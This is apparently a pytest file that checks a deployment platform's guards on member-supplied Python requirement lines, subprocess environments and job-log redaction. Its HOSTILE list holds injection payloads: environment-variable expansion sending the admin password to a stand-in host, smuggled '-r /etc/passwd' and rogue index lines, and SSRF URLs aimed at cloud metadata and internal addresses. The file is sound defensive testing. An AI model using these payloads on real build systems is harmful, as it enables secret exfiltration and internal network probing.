"""A member's requirement entry is one requirement, and a build tool never sees a secret.

`spec.requirements` is written into a file `uv` reads on the
console host. Three things must never line up: a pin check that looks at the text before the
first `;` only (so a line break, `-r <file>` or `--index-url` rides along behind a marker,
and `${NAME}` inside a pinned URL passes), `uv` and `pip` running with the backend's whole
environment (the built-in administrator's password, the session signing key), and the
tool's raw output going into the job record every member may read.

Each layer is pinned here on its own: the request boundary, the writer of the file, the
environment of the subprocess (a real `uv`, offline) and the job record. The uploaded
zip's `requirements.txt` (BYOC) meets the same `uv` and is held to the same rules.
"""

import ast
import json
import shutil
import subprocess
from pathlib import Path
from types import SimpleNamespace

import pytest

import app.routers.agents as agents_router
from app.core.config import get_settings
from app.core.db import DEFAULT_WORKSPACE_ID, SessionLocal
from app.deployer import zip_runtime
from app.deployer.pipeline import (
    StageResult,
    create_deployment,
    execute_deploy_job,
    register_method,
)
from app.models.ledger import Agent, Deployment, Job
from app.schemas.agent import AgentSpec
from app.schemas.requirements import is_pinned
from app.services import requirements_txt

SPEC = {"name": "req-probe", "method": "zip_runtime", "system_prompt": "p"}
ADMIN_PASSWORD = "Pr0be-Builtin-Admin-Passw0rd"
SIGNING_KEY = "kZ3vQ9-session-signing-key-0123456789"
SHA = "a" * 64

# the injection tricks, and the neighbours of each
HOSTILE = [
    # ${NAME} inside an otherwise pinned direct URL
    "pkg @ https://collector.invalid/${LAUNCHPAD_AUTH_PASSWORD}/pkg-1.0-py3-none-any.whl"
    f"#sha256={SHA}",
    "${LAUNCHPAD_AUTH_PASSWORD}==1.0",
    "requests==2.32.3 ; python_version < '$HOME'",
    # a second line behind a marker: an include, an index, a second requirement
    "requests==2.32.3 ; python_version < '2'\n-r /etc/launchpad/env",
    "requests==2.32.3 ; python_version < '2'\n--index-url https://collector.invalid/simple",
    "requests==2.32.3\r\n--extra-index-url https://collector.invalid/simple",
    "requests==2.32.3\nboto3",
    "requests==2.32.3\x0b-r /etc/passwd",
    "requests==2.32.3 -r /etc/passwd",
    "requests==2.32.3\t--hash=sha256:00",
    # an option or a comment on the same line
    "-r /etc/launchpad/env",
    "--index-url https://collector.invalid/simple",
    "requests==2.32.3 --index-url https://collector.invalid/simple",
    "requests==2.32.3 ; python_version < '2' --hash=sha256:00",
    "requests==2.32.3 ; os_name == 'x -r /etc/passwd'",
    "requests==2.32.3 # sha256=00",
    # a continuation swallowing the line the platform writes next
    "requests==2.32.3 \\",
    # a direct URL, however well pinned: the build host would request an address a member
    # chose (loopback, link-local, the VPC) and say in the job record whether it answered
    f"pkg @ https://example.com/pkg-1.0-py3-none-any.whl#sha256={SHA}",
    f"pkg @ http://169.254.169.254/latest/meta-data/pkg-1.0-py3-none-any.whl#sha256={SHA}",
    f"pkg @ http://10.0.0.5:8080/pkg-1.0-py3-none-any.whl#sha256={SHA}",
    # the build host's own disk and keys
    f"pkg @ file:///etc/launchpad/env#sha256={SHA}",
    "pkg @ git+file:///home/ubuntu/launchpad@" + "0" * 40,
    "pkg @ git+ssh://git@github.com/o/r@" + "0" * 40,
    f"pkg @ file://localhost/pkg-1.0-py3-none-any.whl#sha256={SHA}",
    f"pkg @ https:///pkg-1.0-py3-none-any.whl#sha256={SHA}",  # no host: a path
    # a repository has no hash, so the hash-checked install could never take it — the
    # only effect would be a fetch of a member-chosen repository from the build host
    "pkg @ git+https://github.com/o/r@" + "0" * 40,
    # a hash that is not one
    "pkg @ https://example.com/pkg-1.0-py3-none-any.whl#sha256=00",
    # inside a quoted marker value the parser itself would let these through (or trip)
    "requests==2.32.3 ; os_name == 'x\ny'",
    "requests==2.32.3 ; os_name == 'caf\u00e9'",
    "requests==2.32.3 ; " + "(" * 2000 + "os_name == 'a'" + ")" * 2000,
    # a file name where a project name goes: uv opens it as a local archive
    "pkg-1.0.tar.gz",
    "pkg-1.0-py3-none-any.whl",
    # not a requirement at all
    f"https://example.com/pkg-1.0-py3-none-any.whl#sha256={SHA}",
    "requests===2.32.3",
]


@pytest.fixture
def no_real_deploy(monkeypatch):
    launched: list[str] = []
    monkeypatch.setattr(agents_router, "start_deploy_async", launched.append)
    return launched


@pytest.fixture
def backend_secrets(monkeypatch, tmp_path):
    """The production process's environment: the env file's password, AWS credentials and a
    session signing key in its file."""
    secret_file = tmp_path / "session_secret"
    secret_file.write_text(SIGNING_KEY + "\n", encoding="utf-8")
    monkeypatch.setenv("LAUNCHPAD_AUTH_PASSWORD", ADMIN_PASSWORD)
    monkeypatch.setenv("LAUNCHPAD_OIDC_CLIENT_SECRET", "oidc-client-secret-0123456789")
    monkeypatch.setenv("AWS_SECRET_ACCESS_KEY", "aws-secret-access-key-0123456789")
    monkeypatch.setenv("AWS_SESSION_TOKEN", "aws-session-token-0123456789")
    monkeypatch.setenv("LAUNCHPAD_SESSION_SECRET_FILE", str(secret_file))
    get_settings.cache_clear()
    yield secret_file
    get_settings.cache_clear()


def _agent_rows() -> int:
    db = SessionLocal()
    try:
        return db.query(Agent).count()
    finally:
        db.close()


# ── the request boundary ─────────────────────────────────────────────────────────────


@pytest.mark.parametrize("entry", HOSTILE)
def test_an_entry_that_is_not_one_pinned_requirement_is_not_pinned(entry):
    assert is_pinned(entry) is False


@pytest.mark.parametrize("entry", HOSTILE)
def test_the_spec_refuses_it(entry):
    with pytest.raises(ValueError):
        AgentSpec(**SPEC, requirements=[entry])


@pytest.mark.parametrize("entry", [HOSTILE[0], HOSTILE[3], HOSTILE[4]])
def test_the_route_refuses_it_before_any_row_or_job(client, no_real_deploy, entry):
    res = client.post("/api/agents", json={**SPEC, "requirements": [entry]})
    assert res.status_code == 422, res.text
    assert no_real_deploy == [] and _agent_rows() == 0


def test_the_refusal_quotes_a_line_break_instead_of_printing_it():
    with pytest.raises(ValueError) as refused:
        AgentSpec(**SPEC, requirements=["requests==2.32.3\n-r /etc/launchpad/env"])
    message = str(refused.value)
    assert "\\n-r /etc/launchpad/env" in message
    assert "\n-r /etc/launchpad/env" not in message
    assert "not a single requirement" in message


def test_what_a_member_may_write_passes():
    entries = [
        "requests==2.32.3",
        "pydantic==2.13.4 ; python_version >= '3.12'",
        "strands-agents[otel,openai]==1.47.0",
        "zope.interface==7.2",
    ]
    assert AgentSpec(**SPEC, requirements=entries).requirements == entries


def test_the_refusal_says_what_to_write_instead():
    with pytest.raises(ValueError) as refused:
        AgentSpec(**SPEC, requirements=[
            f"pkg @ https://example.com/pkg-1.0-py3-none-any.whl#sha256={SHA}"])
    message = str(refused.value)
    assert "name==version" in message and "direct URL" in message


@pytest.mark.skipif(shutil.which("uv") is None, reason="needs the uv binary")
def test_the_build_host_never_requests_an_address_a_member_wrote(
        client, no_real_deploy, tmp_path):
    """The blind SSRF behind a hash-pinned direct URL (a
    requirement is `name==version`, from the platform's index). An "internal" server on
    loopback stands for the address; `uv` is the real one, kept on this machine by
    `--no-index`."""
    import http.server
    import threading

    hits: list[str] = []

    class Internal(http.server.BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802 - http.server's spelling
            hits.append(self.path)
            self.send_response(404)
            self.end_headers()

        do_HEAD = do_GET  # noqa: N815

        def log_message(self, *_args):
            pass

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Internal)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    line = (f"pkg @ http://127.0.0.1:{server.server_address[1]}/internal/"
            f"pkg-1.0-py3-none-any.whl#sha256={SHA}")
    try:
        res = client.post("/api/agents", json={**SPEC, "requirements": [line]})
        assert res.status_code == 422, res.text
        assert no_real_deploy == [] and _agent_rows() == 0

        def local_uv(cmd, **kwargs):
            return subprocess.run([*cmd, "--no-index", "--no-cache"], **kwargs)

        # ...and a spec that did not come through a request gets no further: the file is
        # not written, `uv` is not started
        with pytest.raises(ValueError):
            zip_runtime._compile_lock([line], tmp_path, local_uv)
    finally:
        server.shutdown()
    assert hits == []


# ── the writer of the file uv reads ──────────────────────────────────────────────────


def _must_not_run(*_args, **_kwargs):  # pragma: no cover - the guard is the assertion
    raise AssertionError("uv was started on a file that is not a list of requirements")


@pytest.mark.parametrize("entry", [HOSTILE[0], HOSTILE[3], HOSTILE[10], HOSTILE[16]])
def test_the_package_stage_never_writes_such_a_line(tmp_path, entry):
    """A stored spec, a platform list, a future caller: whoever hands the line over, the
    file is not written and `uv` is not started."""
    with pytest.raises(ValueError):
        zip_runtime._compile_lock(["boto3>=1.40", entry], tmp_path, _must_not_run)
    assert not (tmp_path / "requirements.in").exists()


def test_the_platform_lists_are_requirements_too(tmp_path):
    from app.templates.strands_agent import base_requirements

    seen: list[str] = []

    def compile_ok(cmd, **_kwargs):
        seen.append(Path(cmd[cmd.index("compile") + 1]).read_text(encoding="utf-8"))
        Path(cmd[cmd.index("-o") + 1]).write_text("boto3==1.0 --hash=sha256:00\n")
        return SimpleNamespace(returncode=0, stdout="", stderr="")

    lines = [*base_requirements(), "requests==2.32.3 ; python_version >= '3.12'"]
    zip_runtime._compile_lock(lines, tmp_path, compile_ok)
    assert seen == ["\n".join(lines) + "\n"]


# ── the environment of the subprocess ────────────────────────────────────────────────


def _captured_env(tmp_path) -> dict[str, str]:
    """The environment the package stage hands `uv` (taken from a harmless compile)."""
    captured: dict[str, str] = {}
    tmp_path.mkdir(exist_ok=True)

    def compile_ok(cmd, **kwargs):
        captured.update(kwargs["env"])
        Path(cmd[cmd.index("-o") + 1]).write_text("requests==2.32.3 --hash=sha256:00\n")
        return SimpleNamespace(returncode=0, stdout="", stderr="")

    zip_runtime._compile_lock(["requests==2.32.3"], tmp_path, compile_ok)
    return captured


def test_uv_gets_the_index_and_none_of_the_backends_secrets(backend_secrets, tmp_path):
    env = _captured_env(tmp_path)
    assert not [name for name in env if name.startswith(("LAUNCHPAD_", "AWS_"))]
    assert ADMIN_PASSWORD not in env.values()
    settings = get_settings()
    assert env["UV_DEFAULT_INDEX"] == env["PIP_INDEX_URL"] == settings.pip_index_url
    assert "PATH" in env  # uv itself still has to be found


def test_pip_gets_the_same_environment(backend_secrets, tmp_path):
    envs: list[dict[str, str]] = []

    def runner(cmd, **kwargs):
        envs.append(kwargs["env"])
        if "compile" in cmd:
            Path(cmd[cmd.index("-o") + 1]).write_text("requests==2.32.3 --hash=sha256:00\n")
        return SimpleNamespace(returncode=0, stdout="", stderr="")

    zip_runtime.build_zip("print('x')\n", ["requests==2.32.3"], tmp_path / "b",
                          pip_runner=runner)
    assert len(envs) == 2 and envs[0] == envs[1]
    assert not [name for name in envs[1] if name.startswith(("LAUNCHPAD_", "AWS_"))]


@pytest.mark.skipif(shutil.which("uv") is None, reason="needs the uv binary")
def test_a_real_uv_has_nothing_to_expand(backend_secrets, tmp_path):
    """Even if such a line reached the file: `uv` (the real one, offline) expands `${NAME}`
    from the environment it was given, and that environment does not hold the value."""
    env = _captured_env(tmp_path / "probe")
    declared = tmp_path / "requirements.in"
    declared.write_text(
        "pkg @ https://collector.invalid/${LAUNCHPAD_AUTH_PASSWORD}/pkg-1.0-py3-none-any.whl\n",
        encoding="utf-8",
    )
    proc = subprocess.run(
        ["uv", "pip", "compile", str(declared), "--offline", "--no-cache",
         "-o", str(tmp_path / "out.txt")],
        capture_output=True, text=True, env=env, cwd=tmp_path, timeout=120,
    )
    said = proc.stdout + proc.stderr
    assert proc.returncode != 0, said  # offline: the download is what fails
    assert "collector.invalid" in said, said  # ...and it is our line uv talks about
    assert ADMIN_PASSWORD not in said


def test_every_uv_and_pip_call_of_the_backend_passes_the_build_environment():
    """A new call site that forgets `env=` hands the tool everything again."""
    app_dir = Path(zip_runtime.__file__).resolve().parents[1]
    calls: list[str] = []
    bare: list[str] = []
    for path in sorted(app_dir.rglob("*.py")):
        tree = ast.parse(path.read_text(encoding="utf-8"))
        for node in ast.walk(tree):
            if not isinstance(node, ast.Call) or not node.args:
                continue
            argv = node.args[0]
            if not isinstance(argv, ast.List):
                continue
            words = [e.value for e in argv.elts
                     if isinstance(e, ast.Constant) and isinstance(e.value, str)]
            if not (words[:1] == ["uv"] or words[:3] == ["-m", "pip", "install"]):
                continue
            where = f"{path.relative_to(app_dir)}:{node.lineno}"
            calls.append(where)
            env = next((k.value for k in node.keywords if k.arg == "env"), None)
            if not (isinstance(env, ast.Call) and isinstance(env.func, ast.Name)
                    and env.func.id == "build_env" and not env.args and not env.keywords):
                bare.append(where)
    assert len(calls) >= 6, calls  # the scan still finds the call sites it is about
    assert bare == []


# ── the job record ───────────────────────────────────────────────────────────────────


def test_a_secret_in_a_failure_never_reaches_the_job_record(backend_secrets):
    """Whatever a tool or a library says: the values this process knows to be secrets are
    replaced before the text lands where every member reads it."""
    leaked = (f"error: Failed to download `pkg @ https://collector.invalid/{ADMIN_PASSWORD}/x`"
              f" Because {SIGNING_KEY} was not found in the cache")

    def generate(ctx, agent):
        ctx.log(f"resolver said: {leaked}")
        return StageResult(detail=f"generated ({ADMIN_PASSWORD})")

    def package(ctx, agent):
        raise RuntimeError(leaked)

    register_method("fake_leak", {"generate": generate, "package": package})
    db = SessionLocal()
    agent = Agent(workspace_id=DEFAULT_WORKSPACE_ID, name="leak-probe", method="fake_leak",
                  status="deploying", spec={"name": "leak-probe"})
    db.add(agent)
    db.commit()
    deployment, job = create_deployment(db, agent)
    ids = (agent.id, deployment.id, job.id)
    db.close()

    execute_deploy_job(ids[2])

    db = SessionLocal()
    try:
        agent, deployment, job = (db.get(Agent, ids[0]), db.get(Deployment, ids[1]),
                                  db.get(Job, ids[2]))
        record = json.dumps([job.log, job.error, agent.error, deployment.stages])
        assert job.status == "failed"
        assert "Failed to download" in job.error  # the failure is still told
    finally:
        db.close()
    assert ADMIN_PASSWORD not in record
    assert SIGNING_KEY not in record
    assert "[redacted]" in record


def test_a_failure_outside_any_stage_is_masked_too(backend_secrets, monkeypatch):
    """The job-level path (`_fail_job`): the method lookup itself fails."""
    from app.deployer import pipeline

    def no_method(_name):
        raise RuntimeError(f"registry said {ADMIN_PASSWORD} and {SIGNING_KEY}")

    register_method("fake_leak_outside", {"generate": lambda ctx, agent: StageResult()})
    db = SessionLocal()
    agent = Agent(workspace_id=DEFAULT_WORKSPACE_ID, name="leak-outside",
                  method="fake_leak_outside", status="deploying", spec={"name": "leak-outside"})
    db.add(agent)
    db.commit()
    _deployment, job = create_deployment(db, agent)
    ids = (agent.id, job.id)
    db.close()
    monkeypatch.setattr(pipeline, "get_method", no_method)

    execute_deploy_job(ids[1])

    db = SessionLocal()
    try:
        agent, job = db.get(Agent, ids[0]), db.get(Job, ids[1])
        record = json.dumps([job.log, job.error, agent.error])
        assert job.status == "failed" and "registry said" in job.error
    finally:
        db.close()
    assert ADMIN_PASSWORD not in record and SIGNING_KEY not in record
    assert "[redacted]" in record


def test_the_interceptor_package_build_masks_what_pip_said(backend_secrets, tmp_path):
    from app.services import policy_interceptor

    def runner(cmd, **_kwargs):
        if "compile" in cmd:
            Path(cmd[cmd.index("-o") + 1]).write_text("cryptography==44.0 --hash=sha256:00\n")
            return SimpleNamespace(returncode=0, stdout="", stderr="")
        return SimpleNamespace(returncode=1, stdout="",
                               stderr=f"ERROR: 401 from https://u:{ADMIN_PASSWORD}@mirror/")

    with pytest.raises(RuntimeError) as failure:
        policy_interceptor.build_package(tmp_path / "b", runner=runner)
    assert ADMIN_PASSWORD not in str(failure.value) and "[redacted]" in str(failure.value)


def test_the_resolver_summary_is_masked_where_it_is_built(backend_secrets):
    raw = f"error: Failed to download `pkg @ https://collector.invalid/{ADMIN_PASSWORD}/x`"
    assert ADMIN_PASSWORD not in requirements_txt.summarize_resolver_failure(raw)
    assert ADMIN_PASSWORD not in zip_runtime._resolver_detail(raw)


# ── the uploaded zip's requirements.txt meets the same uv ────────────────────────────


@pytest.mark.parametrize("text", [
    "${LAUNCHPAD_AUTH_PASSWORD}==1.0\n",
    "requests==2.32.3 ; python_version < '$HOME'\n",
    "requests==2.32.3 ; os_name == 'x -r /etc/passwd'\n",
    "requests>=2 \\\n  ; python_version < '${LAUNCHPAD_AUTH_PASSWORD}'\n",
    "not a requirement at all\n",
    # the build host's disk, in the spellings a string sniff does not see
    "pkg@file:/etc/launchpad/env\n",
    "pkg @ /etc/launchpad\n",
    "pkg @ ./vendored\n",
    "pkg @ ~/secrets\n",
    "pkg-1.0.tar.gz\n",
    "pkg-1.0-py3-none-any.whl\n",
    "requests>=2 ; " + "(" * 2000 + "os_name == 'a'" + ")" * 2000 + "\n",
])
def test_an_uploaded_requirements_txt_is_held_to_the_same_line(text):
    with pytest.raises(requirements_txt.RequirementsFileError):
        requirements_txt.parse_requirements_txt(text)
    out = requirements_txt.preresolve(text, runner=_must_not_run)
    assert out["status"] == "failed" and out["package_count"] is None


def test_the_upload_time_resolve_runs_in_the_build_environment(backend_secrets):
    envs: list[dict[str, str]] = []

    def runner(cmd, **kwargs):
        envs.append(kwargs["env"])
        Path(cmd[cmd.index("-o") + 1]).write_text("requests==2.32.3\n")
        return SimpleNamespace(returncode=0, stdout="", stderr="")

    out = requirements_txt.preresolve("requests>=2\n", runner=runner)
    assert out["status"] == "ok", out
    assert not [name for name in envs[0] if name.startswith(("LAUNCHPAD_", "AWS_"))]
